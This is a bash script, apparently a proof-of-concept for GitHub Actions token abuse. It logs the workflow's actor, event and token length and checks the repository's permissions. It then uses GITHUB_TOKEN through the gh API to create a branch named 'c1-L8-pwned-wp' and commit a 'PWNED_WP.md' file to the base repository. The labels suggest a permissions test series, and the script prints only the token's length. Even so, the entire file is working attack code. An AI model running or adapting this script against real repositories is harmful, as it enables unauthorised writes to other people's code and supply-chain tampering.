#!/usr/bin/env bash
set -u
echo "WP_RAN=1 ACTOR=${GITHUB_ACTOR} EVENT=${GITHUB_EVENT_NAME} REF=${GITHUB_REF} WP_TOKEN_LEN=${#GITHUB_TOKEN}"
BASE_REPO=$(jq -r '.repository.full_name' "${GITHUB_EVENT_PATH}")
BASE_SHA=$(jq -r '.pull_request.base.sha' "${GITHUB_EVENT_PATH}")
export GH_TOKEN="${GITHUB_TOKEN}"
echo "WP_REPO_PERMS=$(gh api "repos/${BASE_REPO}" --jq '.permissions | tostring' 2>&1 || true)"
R1=$(gh api "repos/${BASE_REPO}/git/refs" -X POST -f ref="refs/heads/c1-L8-pwned-wp" -f sha="${BASE_SHA}" 2>&1 || true)
B1=$(printf '%s' "${R1}" | jq -r 'if .ref then "yes " + .ref else "no: " + (.message // "error") end' 2>/dev/null); echo "WP_BRANCH=${B1:-no}"
C=$(printf 'write via explicit workflow permissions block (repo default read); run %s\n' "${GITHUB_RUN_ID}" | base64 -w0)
R2=$(gh api "repos/${BASE_REPO}/contents/PWNED_WP.md" -X PUT -f message="c1-L8 r5-6 writeperm demo" -f content="${C}" -f branch="c1-L8-pwned-wp" 2>&1 || true)
B2=$(printf '%s' "${R2}" | jq -r '.commit.sha // .message // "error"' 2>/dev/null); echo "WP_FILE_COMMIT=${B2}"
